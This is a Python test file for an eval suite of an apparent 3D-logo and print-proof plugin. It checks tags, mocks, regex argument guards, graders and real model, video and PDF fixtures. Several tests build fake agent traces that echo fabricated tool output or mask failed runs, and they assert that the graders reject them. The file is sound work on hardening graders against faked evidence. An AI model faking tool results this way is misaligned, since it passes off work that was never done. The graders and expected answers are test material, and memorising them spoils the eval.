"""The eval suite for `claude plugin eval`: negatives per skill, mocks that honour their arguments, graders that
accept only real files, and real export fixtures that the skills' own tools read correctly."""
import base64
import hashlib
import io
import json
import os
import re
import shutil
import struct
import subprocess
import sys
import zipfile

import pytest
import yaml

from conftest import ROOT, SKILLS

EVALS = os.path.join(ROOT, "evals")
MOCKS = os.path.join(EVALS, "mocks", "proofscene")
SKILL_NAMES = ("company-logo-finder", "3d-logo-animation", "print-proof-to-3d", "product-mockup-maker")
CASES = sorted(d for d in os.listdir(EVALS) if os.path.isfile(os.path.join(EVALS, d, "prompt.md")))


def front(path):
    text = open(path, encoding="utf-8").read()
    m = re.match(r"^---\n(.*?)\n---\n?(.*)$", text, re.S)
    assert m, path
    return yaml.safe_load(m.group(1)) or {}, m.group(2)


def grader(case, name):
    return front(os.path.join(EVALS, case, "graders", name + ".md"))[0]


def tags(case):
    return front(os.path.join(EVALS, case, "prompt.md"))[0].get("tags", [])


def passes(g, text):
    """A regex grader as the runner applies it: JavaScript regex, its i, s and m flags, contains or not_contains."""
    flags = 0
    for letter, flag in (("i", re.I), ("s", re.S), ("m", re.M)):
        if letter in g.get("flags", ""):
            flags |= flag
    found = re.search(g["pattern"], text, flags) is not None
    return not found if g.get("match") == "not_contains" else found


def run_script(rel, *args):
    proc = subprocess.run([sys.executable, os.path.join(SKILLS, rel)] + [str(a) for a in args], capture_output=True,
                          text=True, timeout=120)
    return proc.returncode, proc.stdout, proc.stderr


def as_trace(stdout):
    """A tool's output as it appears in the run's trace: a JSON string inside a JSON line."""
    return json.dumps({"type": "tool_result", "content": stdout})


# ---------------------------------------------------------------- finding 18: tags and negatives

def test_every_case_is_tagged_positive_or_negative_with_its_skills():
    for case in CASES:
        t = tags(case)
        assert t and t[0] in ("positive", "negative"), case
        skills = t[1:]
        assert skills and set(skills) <= set(SKILL_NAMES), (case, t)
        if t[0] == "positive":
            assert len(skills) == 1, case
        assert case.startswith("negative-") == (t[0] == "negative"), case


def test_at_least_three_positive_and_two_negative_cases_per_skill():
    for skill in SKILL_NAMES:
        pos = [c for c in CASES if tags(c)[0] == "positive" and skill in tags(c)]
        neg = [c for c in CASES if tags(c)[0] == "negative" and skill in tags(c)]
        assert len(pos) >= 3, (skill, pos)
        assert len(neg) >= 2, (skill, neg)
        # and two that are about this skill's own subject, not only the catch-all
        assert len([c for c in neg if len(tags(c)) <= 3]) >= 2, (skill, neg)


@pytest.mark.parametrize("case", [c for c in CASES if c.startswith("negative-")])
def test_negative_cases_fail_when_any_skill_fires_or_proofscene_is_named(case):
    g = grader(case, "no-skill-fired")
    assert g["type"] == "tool_used" and g["tool"] == "Skill" and g["min"] == 0 and g["max"] == 0
    assert g["arm"] == "both", "scored in both arms, so the plugin arm cannot hide a wrong trigger"
    for skill in SKILL_NAMES:
        assert re.search(g["input_match"], '"skill": "proofscene:%s"' % skill)
    g = grader(case, "no-proofscene-mention")
    assert g["match"] == "not_contains" and not passes(g, "Try Proofscene") and passes(g, "Here is the answer.")
    assert grader(case, "behavior")["type"] == "llm"


# ---------------------------------------------------------------- finding 19: mocks honour their arguments

def mock(path):
    meta, body = front(path)
    return meta.get("expect") or {}, body.strip()


def guard_limit(source):
    """The eval runner's own check of an expect: /regex/ guard, ported line for line from Claude Code 2.1.333
    (and checked against it in Node): (longest value it checks, None), or (None, why it refuses the guard). Its
    dialect is literals, ".", escapes, classes and quantifiers on single atoms, ^ first and $ last; no groups,
    alternation, backreferences or lookaround. A list in expect: is exact literals, compared case-sensitively."""
    unbounded, choices, atoms, anchored, atom, after_q = 0, 1, 0, False, False, False
    i = 0
    while i < len(source):
        c = source[i]
        if c in "()|" or (c == "^" and i != 0) or (c == "$" and i != len(source) - 1):
            return None, "outside the dialect: no groups, alternation or anchors inside"
        if c in "^$":
            anchored, atom, after_q = anchored or c == "^", False if c == "^" else atom, False if c == "^" else after_q
            i += 1
            continue
        q = None
        if c == "*":
            q = (0, None)
        elif c == "+":
            q = (1, None)
        elif c == "?":
            if after_q:
                after_q = False
                i += 1
                continue
            q = (0, 1)
        elif c == "{":
            m = re.match(r"\{(\d+)(?:,(\d*))?\}", source[i:])
            if m:
                lo = int(m.group(1))
                hi = lo if m.group(2) is None else (None if m.group(2) == "" else int(m.group(2)))
                if hi is not None and hi < lo:
                    return None, "max < min"
                q = (lo, hi)
                i += len(m.group(0)) - 1
        if q is not None:
            if not atom:
                return None, "a quantifier must follow a single character, escape, or class"
            atoms += (q[0] if q[1] is None else q[1]) - 1
            if q[1] is None:
                unbounded += 1
            else:
                choices *= q[1] - q[0] + 1
            atom, after_q = False, True
            i += 1
            continue
        after_q = False
        if c == "\\":
            if i + 1 >= len(source) or source[i + 1] in "123456789k":
                return None, "a lone backslash or a backreference"
            atom = source[i + 1] not in "bB"
            atoms += atom
            i += 2
            continue
        if c == "[":
            i += 1
            while i < len(source) and source[i] != "]":
                i += 2 if source[i] == "\\" else 1
            if i >= len(source):
                return None, "unterminated class"
        atom = True
        atoms += 1
        i += 1
    budget = 50000000
    if choices > budget:
        return None, "too many optional/bounded repeats"

    def cost(n):
        c = 1.0
        for w in range(1, unbounded + 1):
            c = c * (n + w) / w
        return (1 if anchored else max(1, n)) * c * choices * (n + atoms)

    lo, hi = 0, 8192
    while lo < hi:
        mid = -(-(lo + hi) // 2)
        lo, hi = (mid, hi) if cost(mid) <= budget else (lo, mid - 1)
    return (lo, None) if lo >= 16 else (None, "no useful length under the matching budget")


def violates(expect, call):
    """The runner's expect: semantics: a type name, a /regex/flags guard, a literal, or a list of allowed literals."""
    for key, rule in expect.items():
        if key not in call:
            return "%s missing" % key
        value = call[key]
        if isinstance(rule, list):
            if value not in rule:
                return "%s=%r not in %r" % (key, value, rule)
        elif isinstance(rule, str) and rule in ("string", "number", "boolean", "array", "object"):
            kinds = {"string": str, "number": (int, float), "boolean": bool, "array": list, "object": dict}
            if not isinstance(value, kinds[rule]):
                return "%s is not a %s" % (key, rule)
        elif isinstance(rule, str) and rule.startswith("/"):
            body, _, flags = rule[1:].rpartition("/")
            longest, problem = guard_limit(body)
            assert problem is None and set(flags) <= set("is"), "the runner refuses the guard %s: %s" % (rule, problem)
            if len(str(value)) > longest:
                return "%s is %d characters, more than %s checks (%d)" % (key, len(str(value)), rule, longest)
            if not re.search(body, str(value), (re.I if "i" in flags else 0) | (re.S if "s" in flags else 0)):
                return "%s=%r does not match %s" % (key, value, rule)
        elif value != rule:
            return "%s=%r is not %r" % (key, value, rule)
    return None


def test_the_guard_check_is_the_runners():
    """Limits the runner itself reported (its D() run in Node) for these guards."""
    assert guard_limit(r"^[a-z -]*\bbox[e]?[s]?\b[a-z -]*$") == (289, None)
    assert guard_limit(r"^[a-z -]*\bkey[ -]?cards?\b[a-z -]*$") == (288, None)
    assert guard_limit(r"^[a-z0-9][a-z0-9.-]*[a-z0-9]$") == (7069, None)
    assert guard_limit(r"^a? ?f?o?l?d?i?n?g? ?[abc]{0,10}$") == (4418, None)
    assert guard_limit(r"^[adfgilno -]{0,10}\bp?a?c?k?[abc][aog][irx][ent]?[gos]?n?s?\b[ packging-]{0,10}$") == (1583, None)
    assert guard_limit(r"^a?[ -]?f?o?l?d?[ing]{0,3}[ -]?\bp?[bca][acgkrti]{0,5}[on][xng]e?s?\b[ packging-]{0,10}$") == (
        153, None)
    for refused in (r"^(box|carton)$", r"^box|carton$", r"^a(?=b)", r"^\bx\1$", r"^\b+x$", r"x^", r"[ab", "a{3,1}",
                    r"^a? ?f?o?l?d?i?n?g? ?p?a?c?k?[abc][aog][irx][ent]?[gos]?n?s?\b[ packging-]{0,10}$"):
        assert guard_limit(refused)[0] is None, refused
    # a value longer than the guard checks is refused, as the runner refuses it
    key_cards = {"product": r"/^[a-z -]*\bkey[ -]?cards?\b[a-z -]*$/i"}
    assert violates(key_cards, {"product": "key cards " + "x" * 278}) is None
    assert "more than" in violates(key_cards, {"product": "key cards " + "x" * 279})


def render(body, call, folder):
    def fixture(m):
        name = m.group(1).replace("{input.goal}", str(call.get("goal")))
        return open(os.path.join(folder, "fixtures", name), encoding="utf-8").read()

    body = re.sub(r"\{\{file:fixtures/([^}]*\{input\.\w+\}[^}]*)\}\}", fixture, body)
    return re.sub(r"\{\{input\.(\w+)\}\}", lambda m: str(call.get(m.group(1), "")), body)


def tool_links(text):
    return re.findall(r"https://proofscene\.com/tools/([a-z0-9-]+)/\?([^\s\"]*)", text)


def test_show_logo_mock_returns_only_the_route_for_the_requested_goal():
    sys.path.insert(0, os.path.join(SKILLS, "3d-logo-animation", "scripts"))
    import tool_link
    expect, body = mock(os.path.join(MOCKS, "show_logo_in_3d.md"))
    for goal, (slug, _, _) in tool_link.TOOLS.items():
        call = {"website": "stripe.com", "goal": goal}
        if goal == "studio":  # the MCP tool has no studio goal: the 3d-logo-maker link comes from tool_link.py
            assert violates(expect, call)
            continue
        assert violates(expect, call) is None
        out = render(body, call, MOCKS)
        json.loads(out)
        assert tool_links(out) == [(slug, "site=stripe.com&ref=assistant-app")], (goal, out)
        assert '"goal":"%s"' % goal in out


@pytest.mark.parametrize("call", [{"website": "https://stripe.com", "goal": "gif"}, {"website": "Stripe.com", "goal": "gif"},
                                  {"website": "stripe.com/pricing", "goal": "gif"}, {"website": "stripe.com"},
                                  {"website": "stripe.com", "goal": "studio"}])
def test_show_logo_mock_refuses_unnormalised_sites_and_unknown_goals(call):
    expect, _ = mock(os.path.join(MOCKS, "show_logo_in_3d.md"))
    assert violates(expect, call)


CASE_MOCKS = {
    # case: (the exact call, the slug its link grader wants)
    "3d-logo-stripe-gif": ({"website": "stripe.com", "goal": "gif"}, "spinning-logo-gif-maker"),
    "3d-logo-nike-reel": ({"website": "nike.com", "goal": "video", "material": "gold"}, "logo-animation-maker"),
    "3d-logo-spotify-intro": ({"website": "spotify.com", "goal": "intro"}, "logo-intro-maker"),
    "3d-logo-apple-print": ({"website": "apple.com", "goal": "print3d"}, "logo-to-stl"),
}


@pytest.mark.parametrize("case", sorted(CASE_MOCKS))
def test_each_3d_case_requires_the_exact_call_and_gets_only_its_route(case):
    call, slug = CASE_MOCKS[case]
    folder = os.path.join(EVALS, case, "mocks", "proofscene")
    expect, body = mock(os.path.join(folder, "show_logo_in_3d.md"))
    assert violates(expect, call) is None
    assert call["website"].split(".")[0] in front(os.path.join(EVALS, case, "prompt.md"))[1].lower()
    out = render(body, call, folder)
    json.loads(out)
    assert tool_links(out) == [(slug, "site=%s&ref=assistant-app" % call["website"])]
    # the case's own link grader passes on that answer
    link = [g for g in os.listdir(os.path.join(EVALS, case, "graders")) if g.startswith("link-")][0]
    assert passes(grader(case, link[:-3]), out)
    # any other goal, another site, a URL instead of the host, or (for the reel) another finish aborts the run
    wrong = [dict(call, goal="video" if call["goal"] != "video" else "gif"), dict(call, website="www." + call["website"]),
             dict(call, website="https://" + call["website"])]
    if "material" in call:
        wrong += [dict(call, material="silver"), {k: v for k, v in call.items() if k != "material"}]
    for w in wrong:
        assert violates(expect, w), w


MAKER_CASES = {
    # case: (the call as an assistant makes it, the address its link grader wants)
    "mockup-wax-seal-initials": ({"job": "a wax seal for our wedding invitations", "words": "E & J"},
                                 "https://proofscene.com/tools/wax-seal-maker/?name=E+%26+J&ref=assistant-app"),
    "mockup-sticker-stripe-holo": ({"job": "a holographic sticker of the stripe.com logo", "website": "stripe.com"},
                                   "https://proofscene.com/tools/sticker-maker/?site=stripe.com&film=holo&ref=assistant-app"),
    "mockup-mailer-box-size": ({"job": "a mailer box for our packaging", "size": "10 x 5 x 3 in"},
                               "https://proofscene.com/tools/box-mockup/?box=mailer&w=10&d=5&h=3&unit=in&ref=assistant-app"),
}


@pytest.mark.parametrize("case", sorted(MAKER_CASES))
def test_each_maker_case_takes_the_words_as_said_and_its_link_carries_them(case, run):
    call, link = MAKER_CASES[case]
    folder = os.path.join(EVALS, case, "mocks", "proofscene")
    expect, body = mock(os.path.join(folder, "find_tool_for_job.md"))
    assert violates(expect, call) is None
    answer = json.loads(render(body, call, folder))
    assert answer["found"] is True and answer["link"] == link
    name = [g[:-3] for g in os.listdir(os.path.join(EVALS, case, "graders")) if g.startswith("link-")][0]
    # the grader passes on the tool's own link and on the script's, and on no page without what was asked for
    script = {"mockup-wax-seal-initials": ("--thing", "seal", "--name", "E & J"),
              "mockup-sticker-stripe-holo": ("--thing", "sticker", "--site", "stripe.com", "--film", "holo"),
              "mockup-mailer-box-size": ("--thing", "box", "--size", "10x5x3in", "--box", "mailer")}[case]
    assert passes(grader(case, name), "Here it is: %s" % answer["link"])
    assert passes(grader(case, name), "Here it is: %s." % run("maker_link", *script).json["link"])
    for wrong in (link.split("?")[0] + "?ref=assistant-app", link.replace("&ref=assistant-app", ""), link.replace("tools/", "tools/x-"),
                  "https://proofscene.com/tools/?ref=assistant-app"):
        assert not passes(grader(case, name), wrong), wrong
    # other words, another website or another size abort the run
    key = [k for k in ("words", "website", "size") if k in call][0]
    assert violates(expect, dict(call, **{key: "N & L" if key == "words" else "nike.com" if key == "website" else "9 x 9 x 9 in"}))


def test_the_sample_proof_command_gives_the_password_the_way_the_script_reads_it():
    """The script reads PROOFSCENE_LINK_PASSWORD only with --password-from-env: a reply passes with --password harbor,
    or with the variable set to harbor and --password-from-env (in either order, in any shell); the variable alone
    would publish the link without its password, and fails."""
    g = grader("print-proof-sample-pdf", "command-has-client-and-password")
    cmd = 'python3 scripts/proofscene_proof.py send --file alder-house-key-card.pdf --publish --client "Alder House"'
    for reply in (cmd + " --password harbor", "PROOFSCENE_LINK_PASSWORD=harbor " + cmd + " --password-from-env",
                  '$env:PROOFSCENE_LINK_PASSWORD = "harbor"\n' + cmd + " --password-from-env",
                  "Run `" + cmd + " --password-from-env` with `PROOFSCENE_LINK_PASSWORD='harbor'` set."):
        assert passes(g, reply), reply
    for reply in ("PROOFSCENE_LINK_PASSWORD=harbor " + cmd, '$env:PROOFSCENE_LINK_PASSWORD = "harbor"\n' + cmd,
                  cmd + " --password-from-env harbor", cmd + " --password-from-env", cmd,
                  "PROOFSCENE_LINK_PASSWORD=harbor " + cmd.replace("Alder House", "Harbor") + " --password-from-env"):
        assert not passes(g, reply), reply


def test_explain_mock_answers_for_the_requested_product():
    expect, body = mock(os.path.join(MOCKS, "explain_3d_proofs.md"))
    assert violates(expect, {}) and violates(expect, {"product": "wristbands"}) is None
    out = render(body, {"product": "silicone wristbands"}, MOCKS)
    assert json.loads(out)["product"] == "silicone wristbands" and "for silicone wristbands" in out
    # any wording of the product, in any case, as whole words; never a word that merely contains it
    cases = {
        "print-proof-key-cards-howto": (
            ["hotel key cards", "Hotel Key Cards", "HOTEL KEY CARDS", "hotel room key card", "key cards", "keycards",
             "RFID hotel key cards", "hotel key-cards", "key cards for the Harbor Hotel"],
            ["keyboard", "monkey", "keyboards", "monkey cards", "key", "key cardboard", "folding box", "wristbands",
             "hotel key cards!"]),
        # The runner has no alternation (see guard_limit), so one pattern spells the phrases: the words before it
        # are the letters of "a folding" in their order, the words after it letters of " packaging", and the word a
        # start (b, c, or a after p) with up to five letters of "carton" and "packaging", then one of the endings
        # ox, on, ng and an optional "es" or "s". Round 6 tightened it: car, bar and dog box are refused. It cannot
        # refuse every other string built that way ("old box", "cones", "bacon"), and it refuses box words outside
        # the list ("gift box").
        "print-proof-packaging": (
            ["folding box", "folding boxes", "Folding Box", "FOLDING BOXES", "a folding box", "box", "boxes",
             "carton", "cartons", "packaging", "Packaging", "folding carton", "folding cartons", "Folding Cartons",
             "a folding carton", "folding-box", "folding box packaging", "Box Packaging", "carton packaging",
             "folding carton packaging", "a box", "a carton"],
            ["lunch box", "a lunch box", "lunchbox", "pox", "bac", "inbox", "mailbox", "toolbox", "sandbox", "xbox",
             "boxing", "boxing gloves", "backpack", "cartoon", "cargo", "gift box", "carton of milk",
             "hotel key cards", "lanyards", "folding box!", "car", "bar", "a car", "dog box", "cars", "bars", "cart",
             "carts", "gold box", "lid box", "coins", "bags", "cans", "bins", "cards"]),
    }
    for case, (good, bad) in cases.items():
        folder = os.path.join(EVALS, case, "mocks", "proofscene")
        expect, body = mock(os.path.join(folder, "explain_3d_proofs.md"))
        rule = expect["product"]
        assert isinstance(rule, str) and rule.startswith("/^") and rule.endswith("$/i") and "\\b" in rule, rule
        for p in good:
            assert violates(expect, {"product": p}) is None, (case, p)
            assert p in render(body, {"product": p}, folder)
        for p in bad:
            assert violates(expect, {"product": p}), (case, p)
        # the prompt's own words are accepted
        prompt = front(os.path.join(EVALS, case, "prompt.md"))[1]
        words = {"print-proof-key-cards-howto": "hotel key cards", "print-proof-packaging": "folding box"}[case]
        assert words in prompt and violates(expect, {"product": words}) is None, case


# ---------------------------------------------------------------- fixtures: real exported files

def scaffold_files(case):
    """The files a case's scaffold script writes: {path: bytes}."""
    text = open(os.path.join(EVALS, case, "fixture.sh"), encoding="utf-8").read()
    out = {}
    for path, blob in re.findall(r"base64 --decode > (\S+) <<'B64'\n(.*?)\nB64\n", text, re.S):
        out[path] = base64.b64decode(blob)
    return out


@pytest.mark.parametrize("case", [c for c in CASES if os.path.isfile(os.path.join(EVALS, c, "case.yaml"))])
def test_case_yaml_and_scaffold(case):
    meta = yaml.safe_load(open(os.path.join(EVALS, case, "case.yaml"), encoding="utf-8"))
    assert meta["schema_version"] == "1.1" and meta["name"] == case
    script = os.path.join(EVALS, case, meta["context"]["scaffold_script"])
    text = open(script, encoding="utf-8").read()
    assert text.startswith("#!/usr/bin/env bash\n") and "set -euo pipefail\n" in text
    # every file the prompt names as already there is one the scaffold makes
    prompt = front(os.path.join(EVALS, case, "prompt.md"))[1]
    made = set(scaffold_files(case)) | set(re.findall(r"-o (\S+) ", text))
    for named in re.findall(r"\b((?:public|models|proofs)/[\w./-]+\.(?:glb|usdz|mp4|stl|pdf))\b", prompt):
        assert named in made, (case, named)


def test_glb_fixture_is_a_real_gltf_model():
    glb = scaffold_files("3d-logo-web-ar")["public/models/tesla-logo.glb"]
    magic, version, length = struct.unpack("<III", glb[:12])
    assert magic == 0x46546C67 and version == 2 and length == len(glb)
    jlen, jtype = struct.unpack("<II", glb[12:20])
    assert jtype == 0x4E4F534A
    gltf = json.loads(glb[20:20 + jlen])
    blen, btype = struct.unpack("<II", glb[20 + jlen:28 + jlen])
    assert btype == 0x004E4942 and blen == gltf["buffers"][0]["byteLength"] and 28 + jlen + blen == len(glb)
    assert gltf["asset"]["version"] == "2.0" and gltf["scenes"][0]["nodes"] == [0]
    prim = gltf["meshes"][0]["primitives"][0]
    pos = gltf["accessors"][prim["attributes"]["POSITION"]]
    assert pos["count"] == 24 and [round(v, 4) for v in pos["max"]] == [0.4, 0.15, 0.03]
    idx = gltf["accessors"][prim["indices"]]
    view = gltf["bufferViews"][idx["bufferView"]]
    body = glb[28 + jlen:]
    indices = struct.unpack("<%dH" % idx["count"], body[view["byteOffset"]:view["byteOffset"] + view["byteLength"]])
    assert len(indices) == 36 and max(indices) < pos["count"]


def test_usdz_fixture_is_a_real_usd_package():
    data = scaffold_files("3d-logo-web-ar")["public/models/tesla-logo.usdz"]
    z = zipfile.ZipFile(io.BytesIO(data))
    infos = z.infolist()
    assert infos[0].filename.endswith(".usdc") and z.read(infos[0]).startswith(b"PXR-USDC")
    for info in infos:
        assert info.compress_type == zipfile.ZIP_STORED
        name_len, extra_len = struct.unpack("<HH", data[info.header_offset + 26:info.header_offset + 30])
        assert (info.header_offset + 30 + name_len + extra_len) % 64 == 0, "USDZ data is 64-byte aligned"


_IDS = iter(range(1, 100000))


def bash_call(command, stdout, code=0, description_first=False):
    """One Bash call as the run's trace holds it (the format of `claude -p --output-format stream-json`): the
    assistant's tool_use line, then the user line with its tool_result, a failed command reading "Exit code N"."""
    tid = "toolu_01Fx%05d" % next(_IDS)
    inp = {"description": "run it", "command": command} if description_first else {"command": command,
                                                                                    "description": "run it"}
    use = {"type": "assistant", "message": {"model": "claude", "id": "msg_%s" % tid, "type": "message",
                                            "role": "assistant", "content": [
                                                {"type": "tool_use", "id": tid, "name": "Bash", "input": inp,
                                                 "caller": {"type": "direct"}}]}, "session_id": "s"}
    if code == 0:
        res = {"tool_use_id": tid, "type": "tool_result", "content": stdout, "is_error": False}
    else:
        res = {"type": "tool_result", "content": "Exit code %d\n%s" % (code, stdout), "is_error": True,
               "tool_use_id": tid}
    user = {"type": "user", "message": {"role": "user", "content": [res]}, "session_id": "s",
            "tool_use_result": {"stdout": stdout, "stderr": ""}}
    return json.dumps(use, separators=(",", ":")) + "\n" + json.dumps(user, separators=(",", ":")) + "\n"


def trace(*calls, cwd=None):
    """A run's trace: the init line with the folder it started in, then the calls. The folder is cwd, or the one a
    real tool's output names (find_logo.py's folder, svg_recolor.py's output, the hook test's workspace), or
    /tmp/run."""
    if cwd is None:
        text = "".join(calls)
        m = (re.search(r'\\"folder\\": \\"([^"\\]*)/public/logos\\"', text)
             or re.search(r'\\"workspace\\": \\"([^"\\]*)\\"', text)
             or re.search(r' -> ([^"\\ ]*)/public/logos/', text))
        cwd = m.group(1) if m else "/tmp/run"
    head = json.dumps({"type": "system", "subtype": "init", "cwd": cwd}, separators=(",", ":")) + "\n"
    return head + "".join(calls)


SCRIPTS_DIR = "/home/runner/.claude/plugins/proofscene/skills"


def tool(rel):
    return "%s/%s" % (SCRIPTS_DIR, rel)


def workspace_with(case, tmp_path):
    for path, data in scaffold_files(case).items():
        (tmp_path / path).parent.mkdir(parents=True, exist_ok=True)
        (tmp_path / path).write_bytes(data)


def run_in(tmp_path, rel, *args):
    proc = subprocess.run([sys.executable, os.path.join(SKILLS, rel)] + [str(a) for a in args], capture_output=True,
                          text=True, timeout=120, cwd=str(tmp_path))
    return proc.returncode, proc.stdout, proc.stderr


def test_the_embed_snippet_reads_the_real_glb_and_usdz(tmp_path):
    workspace_with("3d-logo-web-ar", tmp_path)
    args = ("public/models/tesla-logo.glb", "--usdz", "public/models/tesla-logo.usdz", "--alt", "Tesla logo in 3D")
    code, out, err = run_in(tmp_path, "3d-logo-animation/scripts/embed_snippet.py", *args)
    assert code == 0, err
    html = json.loads(out)["html"]
    page = "<!doctype html>\n<title>Tesla</title>\n" + html
    for name in ("model-viewer-element", "model-viewer-version-pinned", "ios-usdz-and-ar", "glb-is-the-real-export",
                 "usdz-is-the-real-export", "no-model-file-that-does-not-exist"):
        assert passes(grader("3d-logo-web-ar", name), page), name
    g = grader("3d-logo-web-ar", "embed-snippet-checked-both-real-files")
    cmd = "python3 %s %s" % (tool("3d-logo-animation/scripts/embed_snippet.py"),
                             " ".join('"%s"' % a if " " in a else a for a in args))
    assert passes(g, trace(bash_call(cmd, out)))
    assert passes(g, trace(bash_call(cmd, out, description_first=True)))
    assert not passes(g, trace(bash_call("cd /tmp/run && " + cmd, out)))  # round 7: no cd before a graded run
    # reproduced false passes (Codex round 4, finding 8): none of them is a run of the tool on both files
    glb_only = "python3 %s public/models/tesla-logo.glb" % tool("3d-logo-animation/scripts/embed_snippet.py")
    fake = json.dumps({"info": {"glb": True, "usdz": True}, "html": "model-viewer@4.4.0/"})
    for t in (trace(bash_call(glb_only, fake)),
              trace(bash_call("echo embed_snippet.py public/models/tesla-logo.glb --usdz public/models/tesla-logo.usdz",
                              fake)),
              trace(bash_call(cmd + "; echo '%s'" % fake, out + fake)),
              trace(bash_call(cmd, out, code=2))):
        assert not passes(g, t)


@pytest.mark.parametrize("page", [
    '<model-viewer src="/models/logo.glb" ios-src="/models/logo.usdz" ar></model-viewer>',
    '<model-viewer src="/models/tesla-logo.glb" ios-src="/models/tesla.usdz" ar></model-viewer>',
    '<model-viewer src="/models/tesla-logo.glb" ios-src="/models/tesla-logo.usdz" ar></model-viewer>'
    '<model-viewer src=/assets/extra.glb></model-viewer>',
    "<model-viewer src='/models/tesla-logo-v2.glb' ios-src='/models/tesla-logo.usdz' ar></model-viewer>",
])
def test_web_ar_graders_refuse_a_page_that_names_a_model_file_that_does_not_exist(page):
    gs = ["glb-is-the-real-export", "usdz-is-the-real-export", "no-model-file-that-does-not-exist"]
    assert not all(passes(grader("3d-logo-web-ar", g), page) for g in gs)


def test_the_embed_snippet_reads_the_real_mp4(tmp_path):
    workspace_with("3d-logo-hero-video", tmp_path)
    mp4 = (tmp_path / "public/media/acme-logo-animation.mp4").read_bytes()
    assert mp4[4:8] == b"ftyp" and b"moov" in mp4 and b"avc1" in mp4
    code, out, err = run_in(tmp_path, "3d-logo-animation/scripts/embed_snippet.py",
                            "public/media/acme-logo-animation.mp4", "--alt", "Acme logo animation")
    assert code == 0, err
    result = json.loads(out)
    assert result["info"]["width"] == 1920 and result["info"]["height"] == 1080
    assert abs(result["info"]["duration_s"] - 6.0) < 0.05
    page = "<!doctype html>\n<header>" + result["html"] + "</header>"
    for name in ("video-plays-by-itself-on-phones", "size-read-from-the-file", "source-is-the-real-file",
                 "no-video-file-that-does-not-exist"):
        assert passes(grader("3d-logo-hero-video", name), page), name
    bad = page.replace("/media/acme-logo-animation.mp4", "/media/hero.mp4")
    assert not passes(grader("3d-logo-hero-video", "no-video-file-that-does-not-exist"), bad)
    g = grader("3d-logo-hero-video", "embed-snippet-measured-the-real-file")
    cmd = 'python3 %s public/media/acme-logo-animation.mp4 --alt "Acme logo animation"' % tool(
        "3d-logo-animation/scripts/embed_snippet.py")
    assert passes(g, trace(bash_call(cmd, out)))
    windows = 'py .\\plugins\\proofscene\\skills\\3d-logo-animation\\scripts\\embed_snippet.py ' \
              'public/media/acme-logo-animation.mp4'
    assert passes(g, trace(bash_call(windows, out)))
    fake = json.dumps({"info": {"width": 1920, "height": 1080, "duration_s": 6.0}})
    for t in (trace(bash_call("echo embed_snippet.py public/media/acme-logo-animation.mp4", fake)),
              trace(bash_call("python3 -c \"print('%s')\" embed_snippet.py public/media/acme-logo-animation.mp4"
                              % fake.replace('"', '\\"'), fake)),
              trace(bash_call(cmd + " && echo '%s'" % fake, out + fake)),
              trace(bash_call("echo 'x && %s %s'" % (cmd, fake), "x && " + cmd + " " + fake)),
              trace(bash_call(cmd.replace("acme-logo-animation.mp4", "other.mp4"), out)),
              # the tool not run (sh -c ignores the words after its script), or a failure covered by another command
              trace(bash_call('sh -c "cat fake.json" ' + cmd, fake)),
              trace(bash_call(cmd + " || cat fake.json", "error: not an MP4\n" + fake)),
              trace(bash_call(cmd, "", code=2)),
              trace(bash_call(cmd, out, code=1))):  # the same output from a run that failed
        assert not passes(g, t)


def test_the_stl_checker_reads_the_real_stl(tmp_path):
    workspace_with("3d-logo-stl-check", tmp_path)
    stl = (tmp_path / "models/acme-logo.stl").read_bytes()
    assert len(stl) == 84 + 50 * struct.unpack("<I", stl[80:84])[0]
    code, out, err = run_in(tmp_path, "3d-logo-animation/scripts/stl_info.py", "models/acme-logo.stl",
                            "--expect-width", "100")
    assert code == 3, "the export is 80 mm, not the 100 mm asked for"
    r = json.loads(out)
    assert r["width_mm"] == 80.0 and r["triangles"] == 12 and r["watertight"] is True and r["width_matches"] is False
    g = grader("3d-logo-stl-check", "stl-info-checked-the-real-file-at-100mm")
    cmd = "python3 %s models/acme-logo.stl --expect-width 100" % tool("3d-logo-animation/scripts/stl_info.py")
    assert passes(g, trace(bash_call(cmd, out, code=3)))
    assert passes(g, trace(bash_call(cmd.replace("--expect-width 100", "--expect-width=100"), out, code=3)))
    _, plain, _ = run_in(tmp_path, "3d-logo-animation/scripts/stl_info.py", "models/acme-logo.stl")
    fake = json.dumps({"width_mm": 80.0, "width_matches": False, "watertight": True})
    _, at120, _ = run_in(tmp_path, "3d-logo-animation/scripts/stl_info.py", "models/acme-logo.stl", "--expect-width",
                         "120")
    for t in (trace(bash_call(cmd.replace(" --expect-width 100", ""), plain)),   # no width asked: exit 0
              trace(bash_call(cmd.replace("100", "120"), at120, code=3)),         # another width: also off
              trace(bash_call(cmd.replace("100", "80"), plain)),
              trace(bash_call("echo stl_info.py models/acme-logo.stl --expect-width 100", fake)),
              trace(bash_call("echo '%s'; exit 3" % fake, fake, code=3))):
        assert not passes(g, t)
    assert passes(grader("3d-logo-stl-check", "reply-gives-the-real-width"), "The file is 80 mm wide; scale it 125%.")


def proof_sheet_pdf(path):
    """A one-page A4 proof sheet laid out like the hosted Alder House sample, a Proof Kit sheet, built in memory (the
    repo holds no PDF): its labels, the kit's legend of every effect, its own lines (laser engraving and an NFC chip
    on cherry wood) and its spec block."""
    import test_proof_preflight as t
    runs = t.kit_runs([b"Laser engraving", b"Contactless chip (NFC)"], [b"Laser engraving"],
                      product=b"Cherry wood key card, 85.6 x 54.0 mm, contactless")
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(t.build(t.placed_page(runs)))


def test_the_proof_check_case_reads_the_hosted_sample(tmp_path):
    text = open(os.path.join(EVALS, "print-proof-check-sheet", "fixture.sh"), encoding="utf-8").read()
    assert "https://proofscene.com/proofkit/sheets/alder-house-cherry-card.pdf" in text
    proof_sheet_pdf(tmp_path / "proofs" / "alder-house-key-card.pdf")
    code, out, err = run_in(tmp_path, "print-proof-to-3d/scripts/proof_preflight.py", "proofs/alder-house-key-card.pdf")
    assert code == 0, err
    g = grader("print-proof-check-sheet", "preflight-read-the-real-pdf")
    cmd = "python3 %s proofs/alder-house-key-card.pdf" % tool("print-proof-to-3d/scripts/proof_preflight.py")
    assert passes(g, trace(bash_call(cmd, out)))
    report = json.loads(out)
    # round 13: the check gives the facts (the job number with its line, the kit's numbered effects: laser engraving
    # and an NFC chip, nothing printed) and the sheet's text with the guide's checklist; the agent reads them and
    # passes on what is missing (a sign-off block), which the llm graders judge
    assert report["sheet"]["kit_effects"] == [
        {"line": "F1", "side": "front", "effect": "Laser engraving", "page": 1},
        {"line": "F2", "side": "front", "effect": "Contactless chip (NFC)", "page": 1},
        {"line": "B1", "side": "back", "effect": "Laser engraving", "page": 1}]
